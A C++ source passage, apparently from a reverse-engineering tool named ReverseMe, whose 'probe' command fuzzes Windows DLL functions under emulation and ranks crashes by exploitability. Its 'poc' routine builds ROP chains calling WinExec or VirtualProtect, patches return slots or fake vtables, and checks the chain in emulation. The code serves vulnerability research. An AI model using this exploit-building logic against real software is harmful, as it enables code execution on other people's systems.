    if (!ensure(cb, need)) { std::cerr << "[ERROR] probe poc: cannot size the chain buffer\n"; return 4; }
    chainVA = cb.va + chainOff;
    uint32_t strOff = control == "Return" ? 0x40 : 0x100;
    for (size_t k = 0; k < argText.size() && strOff + k < cb.bytes->size(); ++k) (*cb.bytes)[strOff + k] = (uint8_t)argText[k];
    if (strOff + argText.size() < cb.bytes->size()) (*cb.bytes)[strOff + argText.size()] = 0;
    uint64_t strVA = cb.va + strOff;

    struct Step { uint64_t va; std::string text; bool hasValue; uint64_t value; };
    std::vector<Step> chain; bool complete = true;
    auto addStep = [&](const dcbridge::Gadget* g, bool has, uint64_t v) {
        if (!g) { complete = false; return; }
        chain.push_back({ g->va, g->text, has, v });
    };
    if (callName == "WinExec") {
        if (!popRcx || !popRdx) complete = false;
        addStep(popRcx, true, strVA);
        addStep(popRdx, true, 1);
    } else if (callName == "VirtualProtect") {
        if (!popRcx || !popRdx || !popR8 || !popR9) complete = false;
        addStep(popRcx, true, cb.va & ~0xFFFull);
        addStep(popRdx, true, 0x1000);
        addStep(popR8, true, 0x40);
        addStep(popR9, true, cb.va + chainOff - 8);
    } else if (callName == "ExitProcess") {
        if (!popRcx) complete = false;
        addStep(popRcx, true, 0);
    }
    if (!callG) complete = false; else chain.push_back({ callG->va, callG->text, false, 0 });
    // write the chain into the buffer
    uint32_t at = chainOff;
    for (auto& s : chain) { write64(*cb.bytes, at, s.va); at += 8; if (s.hasValue) { write64(*cb.bytes, at, s.value); at += 8; } }
    if (at + 8 <= cb.bytes->size()) write64(*cb.bytes, at, 0);   // a ret after the chain

    // patch the controlled field / copy source
    bool patched = false; bool needsAdjacent = false;
    if (control == "Return") {
        if (oc.copy && fieldBase) {
            size_t srcOff = (size_t)(oc.copySrc - fieldBase);
            int64_t retOff = (int64_t)(oc.returnSlot - oc.copyDst) + (int64_t)srcOff;
            if (retOff >= 0 && (size_t)retOff + 16 <= cb.bytes->size() && (uint64_t)(retOff - srcOff + 16) <= oc.copyLen) {
                write64(*cb.bytes, (size_t)retOff, pivot ? pivot->va : 0);
                write64(*cb.bytes, (size_t)retOff + 8, chainVA);
                patched = pivot != nullptr;
            } else needsAdjacent = true;
        } else if (fieldParent >= 0 && fieldWidth >= 8) {
            Buf fb = bufOf(fieldParent);
            if (fb.bytes) { write64(*fb.bytes, fieldOff, pivot ? pivot->va : 0); patched = pivot != nullptr; }
            needsAdjacent = true;   // a direct 8-byte store cannot also set the chain pointer
        } else needsAdjacent = true;
    } else {
        // a function pointer: patch the target field. A vtable with a controlled object
        // pointer gets a fake vtable in a new child buffer, patched at the slot offset.
        if (fieldParent >= 0) {
            Buf fb = bufOf(fieldParent);
            if (fb.bytes) {
                if (control == "VTable") {
                    // a fake vtable: the object field points at the child; the call's slot holds the pivot;
                    // the child base holds the chain (the pivot sets rsp to the child VA).
                    probe::ChaseBuf child; child.parent = fieldParent; child.off = fieldOff; child.len = 0x100; child.bytes.assign(0x100, 0);
                    int64_t disp = ctl ? ctl->slotOff : (caseSlot ? caseSlot : slotDisp(oc.insn)); if (disp < 0 || disp + 8 > 0x100) disp = 0;
                    write64(child.bytes, (size_t)disp, pivot ? pivot->va : 0);
                    // copy the chain slots into the child base
                    for (size_t k = 0; k + 8 <= (size_t)(at - chainOff); k += 8) {
                        uint64_t q = 0; for (int b = 0; b < 8; ++b) q |= (uint64_t)(*cb.bytes)[chainOff + k + b] << (8 * b);
                        write64(child.bytes, k, q);
                    }
                    uint64_t childVA = probe::ChaseRunStart((int)in.chase.size());
                    in.chase.push_back(std::move(child));
                    write64(*fb.bytes, fieldOff, childVA);
                    patched = pivot != nullptr;
                    if (disp < (int64_t)(at - chainOff)) complete = false;   // chain would overwrite the slot
                } else {
                    write64(*fb.bytes, fieldOff, pivot ? pivot->va : 0);
                    patched = pivot != nullptr;
                }
            }
        }
    }
    if (!patched || needsAdjacent) complete = false;
    if (control != "Return" && (!pivot || pivot->reg == 4)) complete = false;   // a register pivot reaches the buffer
    if (control != "Return" && control != "VTable" && fieldParent == chainParent && fieldOff < chainOff + 8) complete = false;   // chain would overwrite the pivot field

    // verify: run the patched case and look for the requested import call
    bool verified = false; std::string vwhy;
    if (verify) {
        dcbridge::EmuIn ein = BuildEmuIn(opt, in, opt.fixedReg, opt.fixedMem);
        dcbridge::EmuOut out;
        if (!dcbridge::Emulate(pe, opt.rva, ein, out, err)) vwhy = err;
        else {
            for (auto& c : out.calls) if (lower(c.imp) == lower(callName)) {
                verified = true;
                break;
            }
            if (!verified) vwhy = out.why.empty() ? "the chain did not reach " + callName : out.why;
        }
    }
    // report
    if (json) {
        std::ostringstream o;
        o << "{\"poc\":true,\"control\":\"" << JsonEsc(control) << "\",\"field\":{\"parent\":" << fieldParent << ",\"off\":" << fieldOff
          << ",\"width\":" << fieldWidth << "},\"pivot\":\"" << JsonEsc(pivot ? pivot->text : "") << "\",\"chain\":[";
        for (size_t i = 0; i < chain.size(); ++i) {
            if (i) o << ",";
            o << "{\"va\":\"" << H(chain[i].va) << "\",\"text\":\"" << JsonEsc(chain[i].text) << "\"";
            if (chain[i].hasValue) o << ",\"value\":\"" << H(chain[i].value) << "\"";
            o << "}";
        }
        o << "],\"call\":\"" << JsonEsc(callName) << "\",\"complete\":" << (complete ? "true" : "false")
          << ",\"verified\":" << (verified ? "true" : "false") << ",\"why\":\"" << JsonEsc(vwhy) << "\"}";
        std::cout << o.str() << "\n";
    } else {
        printf("poc %s %s  control=%s\n", moduleName.c_str(), opt.fnName.c_str(), control.c_str());
        printf("field  parent=%d off=0x%X width=%u\n", fieldParent, fieldOff, fieldWidth);
        printf("pivot  %s\n", pivot ? pivot->text.c_str() : "(none)");
        for (size_t i = 0; i < chain.size(); ++i)
            printf("  %-24s %s%s\n", chain[i].text.c_str(), H(chain[i].va).c_str(), chain[i].hasValue ? ("  " + H(chain[i].value)).c_str() : "");
        printf("call   %s%s\n", callName.c_str(), verified ? "  reached" : (complete ? "  not reached" : "  incomplete"));
        if (!vwhy.empty()) printf("why    %s\n", vwhy.c_str());
    }
    if (!outPath.empty()) {
        probe::Finding f; f.input = in; f.module = moduleName; f.rva = rva; f.signature = "poc:" + control; f.primitive = control;
        std::string cj = probe::DumpCase(f, args, opt);
        std::ofstream of(outPath); of << "{\"poc\":true,\"control\":\"" << JsonEsc(control) << "\",\"call\":\"" << JsonEsc(callName)
                                     << "\",\"complete\":" << (complete ? "true" : "false") << ",\"verified\":" << (verified ? "true" : "false")
                                     << ",\"case\":" << cj << "}\n";
    }
    return complete ? 0 : 5;
}

// reverseme probe list <module> [<fn>]: print the stored manifest table(s).
inline int List(int argc, char** argv) {
    if (argc < 4) { std::cerr << "usage: reverseme probe list <module> [<fn>]\n"; return 1; }
    std::string moduleName = ResolveModuleName(argv[3]);
    std::string path; uint64_t base = 0;
    if (!FindModulePath(moduleName, path, base)) { std::cerr << "[ERROR] couldn't find " << moduleName << " on disk.\n"; return 2; }
    std::string pe = WideToUtf8(path);
    std::string sha = annot::Sha256File(pe); if (sha.size() > 16) sha = sha.substr(0, 16);
    std::string baseDir = rmstore::SubDir("probe") + "/" + sha;
    std::vector<std::string> dirs;
    if (argc >= 5) { uint32_t rva = 0; if (!ResolveFnArg(moduleName, path, base, argv[4], rva)) return 1; char rv[16]; snprintf(rv, sizeof rv, "0x%x", rva); dirs.push_back(baseDir + "/" + rv); }
    else {
        std::error_code ec;
        for (auto& e : std::filesystem::directory_iterator(baseDir, ec)) if (e.is_directory()) dirs.push_back(e.path().string());
        if (ec || dirs.empty()) { printf("no probe runs stored for %s (%s)\n", moduleName.c_str(), baseDir.c_str()); return 0; }
    }
    for (auto& d : dirs) {
        std::ifstream mf(d + "/manifest.jsonl");
        if (!mf) continue;
        printf("# %s\n", d.c_str());
        printf("%-12s %-22s %-18s %-7s %-5s %s\n", "kind", "at", "fault addr", "region", "hits", "file");
        std::string line;
        while (std::getline(mf, line)) {
            if (line.empty()) continue; rmjson::Value v; std::string e; if (!rmjson::Parse(line, v, e)) continue;
            printf("%-12s %-22s %-18s %-7s %-5d %s\n", v["kind"].str().c_str(), v["at"].str("-").c_str(),
                   v["fault_addr"].str("-").c_str(), v["region"].str("-").c_str(), (int)v["hits"].num(), v["file"].str().c_str());
        }
    }
    return 0;
}

// ---- batch mode: probe every (filtered) function in a module ----------------
struct BatchOpts {
    std::string filter, outDir;
    int minSize = 0, maxSize = 0, maxFns = 200, cases = 500, shrinkRounds = 3, maxCorpus = 4096, followDepth = 3, chaseDepth = 3;
    uint64_t seed = 1, maxSteps = 40000, maxMs = 0;
    bool strictMem = true, followCalls = true, chase = true, json = false, rankPrimitive = true;
};
struct BatchRow {
    uint32_t rva = 0, size = 0;
    std::string name, err, topKind, topAt, topExplain;
    int cases = 0, retained = 0, unsupported = 0, topRank = 0, bypass = 0; size_t findings = 0;
};

// probe <module> --batch: enumerate functions (.pdata, via `funcs --json`), run probe on each with a reduced
// case budget, and print a table ranked by distinct-fault count. Per-function cases live under <store>/probe/<sha>/batch/<rva>.
inline int RunBatch(const std::string& moduleName, const std::string& dll, const BatchOpts& bo) {
    std::string path; uint64_t base = 0;
    if (!dll.empty()) { path = WidenUtf8(dll); if (!ReadPeImageBase(path, base)) { std::cerr << "[ERROR] probe: can't read --dll path\n"; return 2; } NoteResolvedDll(path); }
    else if (!FindModulePath(moduleName, path, base)) { std::cerr << "[ERROR] probe: couldn't find " << moduleName << " on disk. Pass --dll <path>.\n"; return 2; }
    std::string pe = WideToUtf8(path);

    // the authoritative function list (.pdata + discovered + named), from a child `funcs --json`
    std::string self = hybridverb::SelfExePath();
    std::error_code ec;
    std::string tmp = (std::filesystem::temp_directory_path(ec) / ("rm_probe_funcs_" + std::to_string(::getpid()) + ".json")).string();
    std::vector<std::string> fa = { self, "funcs", moduleName, "--all", "--json" };
    if (!dll.empty()) { fa.push_back("--dll"); fa.push_back(pe); }
    if (hybridverb::RunCapturing(fa, tmp) != 0) { std::cerr << "[ERROR] probe: couldn't list functions (funcs --json)\n"; return 2; }
    std::ifstream ff(tmp); std::string fjs((std::istreambuf_iterator<char>(ff)), std::istreambuf_iterator<char>()); ff.close();
    std::filesystem::remove(tmp, ec);
    rmjson::Value fv; std::string perr;
    if (!rmjson::Parse(fjs, fv, perr)) { std::cerr << "[ERROR] probe: bad funcs JSON: " << perr << "\n"; return 2; }

    std::string flt = LowerCopy(bo.filter);
    const rmjson::Value& arr = fv["functions"];
    std::vector<std::pair<uint32_t, uint32_t>> todo;   // (rva, size)
    std::vector<std::string> todoName;
    for (size_t i = 0; i < arr.size(); ++i) {
        uint32_t rva = (uint32_t)strtoul(arr[i]["rva"].str("0").c_str(), nullptr, 0);
        uint32_t sz  = (uint32_t)arr[i]["size"].num(0);
        std::string nm = arr[i]["name"].str();
        if (sz == 0) continue;                                  // named-only / no .pdata extent: can't bound a probe
        if (bo.minSize && (int)sz < bo.minSize) continue;
        if (bo.maxSize && (int)sz > bo.maxSize) continue;
        if (!flt.empty() && LowerCopy(nm).find(flt) == std::string::npos) continue;
        todo.push_back({ rva, sz }); todoName.push_back(nm);
        if ((int)todo.size() >= bo.maxFns) break;
    }
    if (todo.empty()) { std::cerr << "[ERROR] probe: no functions matched (filter/size). " << arr.size() << " function(s) in the module.\n"; return 2; }

    std::string sha = annot::Sha256File(pe); if (sha.size() > 16) sha = sha.substr(0, 16);
    std::string batchDir = bo.outDir.empty() ? (rmstore::SubDir("probe") + "/" + sha + "/batch") : bo.outDir;
    std::filesystem::create_directories(batchDir, ec);
    auto nameAt = NameAt(moduleName, pe, base);

    std::cerr << "[ReverseMe] probe batch: " << todo.size() << " function(s), " << bo.cases
              << " cases each, follow " << (bo.followCalls ? std::to_string(bo.followDepth) : std::string("off"))
              << "  ->  " << batchDir << "\n";

    std::ofstream manifest(batchDir + "/batch.jsonl");
    std::vector<BatchRow> rows;
    std::vector<std::pair<int, uint64_t>> noReg; std::vector<std::pair<uint64_t, std::vector<uint8_t>>> noMem;
    for (size_t i = 0; i < todo.size(); ++i) {
        uint32_t rva = todo[i].first;
        BatchRow row; row.rva = rva; row.size = todo[i].second; row.name = todoName[i];
        probe::ProbeOptions opt;
        opt.module = moduleName; opt.pePath = pe; opt.base = base; opt.rva = rva;
        opt.seed = bo.seed; opt.maxSteps = bo.maxSteps; opt.maxMs = bo.maxMs;
        opt.cases = bo.cases; opt.shrinkRounds = bo.shrinkRounds; opt.maxCorpus = bo.maxCorpus; opt.strictMem = bo.strictMem;
        opt.followCalls = bo.followCalls; opt.followDepth = bo.followDepth;
        opt.chase = bo.chase; opt.chaseDepth = bo.chaseDepth;
        opt.moduleSha = sha;
        opt.nameAt = nameAt; opt.fnName = nameAt(base + rva);
        char rv[16]; snprintf(rv, sizeof rv, "0x%x", rva);
        opt.outDir = batchDir + "/" + rv;
        DefaultArgs(pe, rva, opt.args);
        probe::ProbeResult res; std::string err;
        fprintf(stderr, "  [%zu/%zu] %s (%u b) ... ", i + 1, todo.size(), opt.fnName.c_str(), row.size);
        fflush(stderr);
        if (!RunProbeOn(opt, noReg, noMem, res, err)) { row.err = err; fprintf(stderr, "skip (%s)\n", err.c_str()); }
        else {
            row.cases = res.cases; row.retained = res.retained; row.unsupported = res.unsupported; row.findings = res.findings.size();
            for (auto& t : res.findings) {
                if (t.cookieBypass) ++row.bypass;
                if (t.rank > row.topRank) {
                    row.topRank = t.rank; row.topKind = t.kind; row.topAt = nameAt(t.ip); row.topExplain = t.explain;
                }
            }
            fprintf(stderr, "%zu fault(s)%s\n", res.findings.size(), res.findings.empty() ? "" : (" [" + row.topKind + "]").c_str());
            std::ostringstream mj;
            mj << "{\"rva\":\"" << rv << "\",\"name\":\"" << JsonEsc(row.name) << "\",\"size\":" << row.size
               << ",\"cases\":" << row.cases << ",\"findings\":" << row.findings << ",\"faults\":[";
            for (size_t k = 0; k < res.findings.size(); ++k) { auto& f = res.findings[k];
                mj << (k ? "," : "") << "{\"kind\":\"" << JsonEsc(f.kind) << "\",\"at\":\"" << JsonEsc(nameAt(f.ip))
                   << "\",\"region\":\"" << JsonEsc(f.region) << "\",\"hits\":" << f.hits
                   << ",\"insn\":\"" << JsonEsc(f.insn) << "\",\"explain\":\"" << JsonEsc(f.explain) << "\"}"; }
            mj << "]}";
            manifest << mj.str() << "\n";
        }
        rows.push_back(row);
    }
    manifest.close();

    std::stable_sort(rows.begin(), rows.end(), [&](const BatchRow& a, const BatchRow& b) {
        if (bo.rankPrimitive && a.topRank != b.topRank) return a.topRank > b.topRank;
        if (a.findings != b.findings) return a.findings > b.findings;
        return a.rva < b.rva;
    });

    size_t withFaults = 0, totalFaults = 0;
    for (auto& r : rows) { if (r.findings) ++withFaults; totalFaults += r.findings; }
    if (bo.json) {
        std::ostringstream js;
        js << "{\"batch\":true,\"module\":\"" << JsonEsc(moduleName) << "\",\"functions\":" << rows.size()
           << ",\"with_faults\":" << withFaults << ",\"total_faults\":" << totalFaults << ",\"results\":[";
        for (size_t i = 0; i < rows.size(); ++i) { auto& r = rows[i];
            char rv[16]; snprintf(rv, sizeof rv, "0x%x", r.rva);
            js << (i ? "," : "") << "{\"rva\":\"" << rv << "\",\"name\":\"" << JsonEsc(r.name) << "\",\"size\":" << r.size
               << ",\"findings\":" << r.findings << ",\"rank\":" << r.topRank << ",\"cookie_bypass\":" << r.bypass << ",\"top\":\"" << JsonEsc(r.topKind) << "\""
               << ",\"top_at\":\"" << JsonEsc(r.topAt) << "\",\"top_explain\":\"" << JsonEsc(r.topExplain) << "\""
               << (r.err.empty() ? "" : (",\"error\":\"" + JsonEsc(r.err) + "\"").c_str()) << "}"; }
        js << "]}";
        std::cout << js.str() << "\n";
    } else {
        printf("probe batch %s: %zu function(s) probed, %zu with faults, %zu distinct fault(s) total\n",
               moduleName.c_str(), rows.size(), withFaults, totalFaults);
        printf("\n%-20s %-44s %-7s %-7s %-5s %-7s %s\n", "va", "function", "size", "faults", "rank", "bypass", "top");
        for (auto& r : rows) {
            if (r.findings == 0 && r.err.empty()) continue;   // list only functions with findings (or errors)
            char va[20]; snprintf(va, sizeof va, "0x%llX", (unsigned long long)(base + r.rva));
            if (!r.err.empty()) printf("%-20s %-44s %-7u %-7s %-5s %-7s %s\n", va, r.name.c_str(), r.size, "-", "-", "-", ("skip: " + r.err).c_str());
            else printf("%-20s %-44s %-7u %-7zu %-5d %-7d %s\n", va, r.name.c_str(), r.size, r.findings, r.topRank, r.bypass, r.topKind.c_str());
        }
        printf("\ncases stored under %s  (probe replay <module> <case.json>)\n", batchDir.c_str());
    }
    return 0;
}

inline int Run(int argc, char** argv) {
    // subcommands: replay / list
    if (argc >= 3 && std::string(argv[2]) == "--selftest") {
        std::string rep; bool ok = probe::SelfTest(rep); fputs(rep.c_str(), stdout); return ok ? 0 : 1;
    }
    std::string sub = argc >= 3 ? argv[2] : "";
    if (sub == "replay") return Replay(argc, argv);
    if (sub == "list") return List(argc, argv);
    if (sub == "gadgets") return Gadgets(argc, argv);
    if (sub == "poc") return Poc(argc, argv);

    std::vector<std::string> pos; std::string dll, argsSpec, outDir;
    std::vector<std::string> corpusDirs; bool resume = false;
    bool json = false, dryRun = false, strictMem = true, followCalls = true, chase = true;
    uint64_t seed = 1, maxSteps = 200000, maxMs = 0;
    int cases = 2000, shrinkRounds = 3, maxCorpus = 4096, followDepth = 3, chaseDepth = 3;
    bool batch = false, maxStepsSet = false, casesSet = false, rankPrimitive = true;
    std::string filter; int minSize = 0, maxSize = 0, maxFns = 200;
    std::vector<std::pair<int, uint64_t>> fixedReg;
    std::vector<std::pair<uint64_t, std::vector<uint8_t>>> fixedMem;
    auto bad = [&](const std::string& what) { std::cerr << "[ERROR] probe: " << what << "\n"; return Usage(); };
    for (int i = 2; i < argc; ++i) {
        std::string a = argv[i];
        auto next = [&]() -> std::string { return i + 1 < argc ? std::string(argv[++i]) : std::string(); };
        if (a == "--json") json = true;
        else if (a == "--dry-run") dryRun = true;
        else if (a == "--strict-memory") strictMem = true;
        else if (a == "--no-strict-memory") strictMem = false;
        else if (a == "--follow") { followCalls = true; std::string v = (i + 1 < argc && isdigit((unsigned char)argv[i + 1][0])) ? next() : ""; if (!v.empty()) followDepth = atoi(v.c_str()); }
        else if (a == "--no-follow") followCalls = false;
        else if (a == "--follow-depth") { uint64_t v; if (!emuverb::ParseU64(next(), v)) return bad("--follow-depth needs a number"); followDepth = (int)v; followCalls = v > 0; }
        else if (a == "--chase") { chase = true; std::string v = (i + 1 < argc && isdigit((unsigned char)argv[i + 1][0])) ? next() : ""; if (!v.empty()) chaseDepth = atoi(v.c_str()); }
        else if (a == "--no-chase") chase = false;
        else if (a == "--chase-depth") { uint64_t v; if (!emuverb::ParseU64(next(), v)) return bad("--chase-depth needs a number"); chaseDepth = (int)v; chase = v > 0; }
        else if (a == "--dll") dll = next();
        else if (a == "--args") argsSpec = next();
        else if (a == "--out") outDir = next();
        else if (a == "--corpus") { std::string d = next(); if (!d.empty()) corpusDirs.push_back(d); }
        else if (a == "--resume") resume = true;
        else if (a == "--seed") { if (!emuverb::ParseU64(next(), seed)) return bad("--seed needs a number"); }
        else if (a == "--cases") { uint64_t v; if (!emuverb::ParseU64(next(), v)) return bad("--cases needs a number"); cases = (int)v; casesSet = true; }
        else if (a == "--batch") batch = true;
        else if (a == "--rank") { std::string r = next(); if (r == "count") rankPrimitive = false; else if (r == "primitive") rankPrimitive = true; else return bad("--rank takes count or primitive"); }
        else if (a == "--filter") filter = next();
        else if (a == "--min-size") { uint64_t v; if (!emuverb::ParseU64(next(), v)) return bad("--min-size needs a number"); minSize = (int)v; }
        else if (a == "--max-size") { uint64_t v; if (!emuverb::ParseU64(next(), v)) return bad("--max-size needs a number"); maxSize = (int)v; }
        else if (a == "--max-fns") { uint64_t v; if (!emuverb::ParseU64(next(), v)) return bad("--max-fns needs a number"); maxFns = (int)v; }
        else if (a == "--max-steps") { if (!emuverb::ParseU64(next(), maxSteps)) return bad("--max-steps needs a number"); maxStepsSet = true; }
        else if (a == "--max-ms") { if (!emuverb::ParseU64(next(), maxMs)) return bad("--max-ms needs a number"); }
        else if (a == "--shrink-rounds") { uint64_t v; if (!emuverb::ParseU64(next(), v)) return bad("--shrink-rounds needs a number"); shrinkRounds = (int)v; }
        else if (a == "--max-corpus") { uint64_t v; if (!emuverb::ParseU64(next(), v)) return bad("--max-corpus needs a number"); maxCorpus = (int)v; }
        else if (a == "--reg" || a == "--mem") {
            std::string kv = next(); size_t eq = kv.find('=');
            if (eq == std::string::npos) return bad(a + " takes KEY=VALUE");
            std::string k = kv.substr(0, eq), v = kv.substr(eq + 1);
            if (a == "--reg") { int r = emuverb::RegIndex(k); uint64_t x; if (r < 0 || r == 4) return bad("unknown register " + k + " (rsp is fixed)"); if (!emuverb::ParseU64(v, x)) return bad("bad value " + v); fixedReg.push_back({ r, x }); }
            else { uint64_t va; if (!emuverb::ParseU64(k, va)) return bad("bad address " + k); if (v.size() % 2) return bad("--mem HEX needs whole bytes"); std::vector<uint8_t> bytes; for (size_t j = 0; j < v.size(); j += 2) { unsigned b; if (sscanf(v.c_str() + j, "%2x", &b) != 1) return bad("bad hex " + v); bytes.push_back((uint8_t)b); } fixedMem.push_back({ va, bytes }); }
        }
        else if (a.size() > 1 && a[0] == '-' && !isdigit((unsigned char)a[1])) return bad("unknown option " + a);
        else pos.push_back(a);
    }

    // following executes real callee code; without an explicit --max-steps a lower budget keeps non-faulting
    // cases (parser loops run to the cap) affordable. A stub-only run keeps the generous default.
    if (followCalls && !maxStepsSet) maxSteps = 40000;

    // batch mode: probe every (filtered) function in the module. `probe <module> --batch`
    BatchOpts bo; bo.filter = filter; bo.minSize = minSize; bo.maxSize = maxSize; bo.maxFns = maxFns;
    bo.seed = seed; bo.cases = casesSet ? cases : 500; bo.maxSteps = maxSteps; bo.maxMs = maxMs;
    bo.shrinkRounds = shrinkRounds; bo.maxCorpus = maxCorpus; bo.strictMem = strictMem;
    bo.followCalls = followCalls; bo.followDepth = followDepth; bo.chase = chase; bo.chaseDepth = chaseDepth; bo.json = json; bo.outDir = outDir;
    bo.rankPrimitive = rankPrimitive;
    if (batch) {
        if (pos.size() != 1 || pos[0].find('+') != std::string::npos) return bad("--batch takes a module only (no function): probe <module> --batch");
        return RunBatch(ResolveModuleName(pos[0]), dll, bo);
    }

    std::string moduleName, fnTok;
    if (pos.size() == 1 && pos[0].find('+') != std::string::npos) { size_t p = pos[0].find('+'); moduleName = ResolveModuleName(TrimCopy(pos[0].substr(0, p))); fnTok = TrimCopy(pos[0].substr(p + 1)); }
    else if (pos.size() == 2) { moduleName = ResolveModuleName(pos[0]); fnTok = pos[1]; }
    else return Usage();

    std::string path; uint64_t base = 0;
    if (!dll.empty()) { path = WidenUtf8(dll); if (!ReadPeImageBase(path, base)) { std::cerr << "[ERROR] can't read --dll path\n"; return 2; } NoteResolvedDll(path); }
    else if (!FindModulePath(moduleName, path, base)) { std::cerr << "[ERROR] couldn't find " << moduleName << " on disk. Pass --dll <path>.\n"; return 2; }
    uint32_t rva = 0;
    if (!ResolveFnArg(moduleName, path, base, fnTok, rva)) return 1;
    std::string pe = WideToUtf8(path);

    probe::ProbeOptions opt;
    opt.module = moduleName; opt.pePath = pe; opt.base = base; opt.rva = rva;
    opt.seed = seed; opt.maxSteps = maxSteps; opt.maxMs = maxMs;
    opt.cases = cases; opt.shrinkRounds = shrinkRounds; opt.maxCorpus = maxCorpus; opt.strictMem = strictMem;
    opt.followCalls = followCalls; opt.followDepth = followDepth;
    opt.chase = chase; opt.chaseDepth = chaseDepth;
    opt.corpusDirs = corpusDirs; opt.resume = resume;
    opt.nameAt = NameAt(moduleName, pe, base);
    opt.fnName = opt.nameAt(base + rva);
    opt.outDir = outDir.empty() ? DefaultOut(pe, rva) : outDir;
    { std::string sha = annot::Sha256File(pe); opt.moduleSha = sha.size() > 16 ? sha.substr(0, 16) : sha; }

    // the argument model
    if (!argsSpec.empty()) {
        size_t p = 0;
        while (p <= argsSpec.size()) {
            size_t q = argsSpec.find(',', p);
            std::string e = argsSpec.substr(p, q == std::string::npos ? std::string::npos : q - p);
            if (!e.empty()) {
                size_t eq = e.find('='); if (eq == std::string::npos) return bad("--args entries are reg=TYPE: " + e);
                int slot = RegToArg(e.substr(0, eq)); if (slot < 0) return bad("--args register must be rcx/rdx/r8/r9: " + e);
                std::string err; if (!ParseArgType(slot, e.substr(eq + 1), opt.args, fixedReg, err)) return bad(err);
            }
            if (q == std::string::npos) break; p = q + 1;
        }
    } else {
        DefaultArgs(pe, rva, opt.args);
    }

    if (dryRun) {
        printf("probe %s %s\n", moduleName.c_str(), opt.fnName.c_str());
        printf("args:    %s\n", ArgsLabel(opt.args, fixedReg).c_str());
        printf("seed:    %llu   cases: %d   max-steps: %llu   strict-memory: %s\n",
               (unsigned long long)seed, cases, (unsigned long long)maxSteps, strictMem ? "on" : "off");
        printf("out:     %s\n", opt.outDir.c_str());
        auto seeds = probe::SeedTable(opt);
        size_t corpusN = probe::LoadCorpus(opt).size();
        printf("seeds:   %zu generated seed case(s)", seeds.size());
        if (!corpusDirs.empty() || resume) printf("  + %zu corpus case(s)", corpusN);
        printf("\n");
        printf("(dry run: nothing executed)\n");
        return 0;
    }

    // --json: stream one object per search case, then a summary object
    if (json) {
        opt.onCase = [](int caseNo, const probe::Input& in, const probe::Outcome& oc) {
            char b[64]; auto H = [&](uint64_t v) { snprintf(b, sizeof b, "\"0x%llX\"", (unsigned long long)v); return std::string(b); };
            std::ostringstream js;
            js << "{\"case\":" << caseNo << ",\"seed\":" << in.seed
               << ",\"kind\":\"" << JsonEsc(oc.kind) << "\",\"region\":\"" << JsonEsc(oc.region) << "\""
               << ",\"signature\":\"" << JsonEsc(oc.signature) << "\",\"fault_addr\":" << H(oc.faultAddr)
               << ",\"ip\":" << H(oc.ip) << ",\"steps\":" << oc.steps
               << ",\"pcs\":" << oc.pcs.size() << ",\"null_page\":" << (oc.nullPage ? "true" : "false") << "}";
            std::cout << js.str() << "\n";
        };
    }

    // analyse the function once, then run every case (and every shrink re-run) against it
    opt.fixedReg = fixedReg; opt.fixedMem = fixedMem;   // stored with each case so replay reconstructs them (P0.1)
    probe::ProbeResult res;
    std::string rerr;
    if (!RunProbeOn(opt, fixedReg, fixedMem, res, rerr)) { std::cerr << "[ERROR] probe: " << rerr << "\n"; return 3; }

    std::cerr << "[ReverseMe] probe store: " << opt.outDir << "\n";
    if (json) {
        char b[64]; auto H = [&](uint64_t v) { snprintf(b, sizeof b, "\"0x%llX\"", (unsigned long long)v); return std::string(b); };
        std::ostringstream js;
        js << "{\"summary\":true,\"module\":\"" << JsonEsc(moduleName) << "\",\"rva\":" << H(rva)
           << ",\"name\":\"" << JsonEsc(opt.fnName) << "\",\"cases\":" << res.cases << ",\"retained\":" << res.retained
           << ",\"new_insns\":" << res.newInsns << ",\"unsupported\":" << res.unsupported << ",\"faults\":[";
        for (size_t i = 0; i < res.findings.size(); ++i) { auto& f = res.findings[i];
            js << (i ? "," : "") << "{\"signature\":\"" << JsonEsc(f.signature) << "\",\"kind\":\"" << JsonEsc(f.kind)
               << "\",\"region\":\"" << JsonEsc(f.region) << "\",\"address_region\":\"" << JsonEsc(f.addressRegion) << "\",\"at\":\"" << JsonEsc(opt.nameAt(f.ip)) << "\",\"fault_addr\":" << H(f.faultAddr)
               << ",\"ip\":" << H(f.ip) << ",\"ip_rva\":" << H(f.ip >= base ? f.ip - base : 0)
               << ",\"hits\":" << f.hits << ",\"shrink\":{\"before\":" << f.shrinkBefore << ",\"after\":" << f.shrinkAfter << "}"
               << ",\"access\":\"" << (f.write ? "write" : "read") << "\",\"size\":" << f.size
               << ",\"insn\":\"" << JsonEsc(f.insn) << "\",\"base_reg\":\"" << JsonEsc(f.baseReg) << "\",\"base\":" << H(f.base)
               << ",\"origin\":\"" << JsonEsc(f.origin) << "\""
               << ",\"primitive\":\"" << JsonEsc(f.primitive) << "\",\"rank\":" << f.rank
               << ",\"controlled\":{\"dst\":" << (f.controlledDst ? "true" : "false")
               << ",\"src\":" << (f.controlledSrc ? "true" : "false")
               << ",\"len\":" << (f.controlledLen ? "true" : "false")
               << ",\"value\":" << (f.controlledValue ? "true" : "false")
               << ",\"target\":" << (f.controlledTarget ? "true" : "false") << "}"
               << ",\"return_slot\":" << (f.returnSlot ? "true" : "false")
               << ",\"cookie_slot\":" << (f.cookieSlot ? "true" : "false")
               << ",\"cookie_protected\":" << (f.cookieProtected ? "true" : "false")
               << ",\"full_overwrite\":" << (f.fullOverwrite ? "true" : "false")
               << ",\"write_what_where\":" << ((f.write && f.controlledDst && f.controlledValue) ? "true" : "false")
               << ",\"control_flow\":" << ((f.controlledTarget && (f.kind == "exec" || f.kind == "pointer" || f.kind == "stack.smash" || f.kind == "call" || f.kind == "vtable")) ? "true" : "false")
               << ",\"cookie_bypass\":" << (f.cookieBypass ? "true" : "false")
               << ",\"seed_dependent\":" << (f.seedDependent ? "true" : "false");
            if (f.valueKnown) js << ",\"value\":" << H(f.value) << ",\"value_reg\":\"" << JsonEsc(f.valueReg) << "\"";
            if (!f.valueOrigin.empty()) js << ",\"value_origin\":\"" << JsonEsc(f.valueOrigin) << "\"";
            if (f.copy) js << ",\"copy\":{\"op\":\"" << JsonEsc(f.copyName) << "\",\"dst\":" << H(f.copyDst)
                            << ",\"src\":" << H(f.copySrc) << ",\"len\":" << H(f.copyLen)
                            << ",\"dst_origin\":\"" << JsonEsc(f.dstOrigin) << "\",\"src_origin\":\"" << JsonEsc(f.srcOrigin)
                            << "\",\"len_origin\":\"" << JsonEsc(f.lenOrigin) << "\"}";
            if (!f.targetOrigin.empty()) js << ",\"target_origin\":\"" << JsonEsc(f.targetOrigin) << "\"";
